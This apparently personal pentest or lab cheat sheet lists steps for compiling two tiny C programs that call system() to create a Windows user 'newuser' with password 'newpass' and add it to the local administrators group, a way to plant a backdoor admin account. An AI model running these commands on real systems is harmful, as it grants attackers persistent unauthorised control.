## Notes
* Already had admin privilege

## Check if has admin privilege
* mkdir C:\test

## Add newuser with newpass
* `vim addnewuser.c`
* `#include <stdlib.h> /* system, NULL, EXIT_FAILURE */`
* `int main ()`
* `{`
* `int i;`
* `i=system ("net user newuser newpass /add");`
* `return 0;`
* `}`

## Add newuser to admin group
* `vim addusertoAdmin.c`
* `#include <stdlib.h> /* system, NULL, EXIT_FAILURE */`
* `int main ()`
* `{`
* `int i;`
* `i=system ("net localgroup administrators newuser /add");`
* `return 0;`
`}`
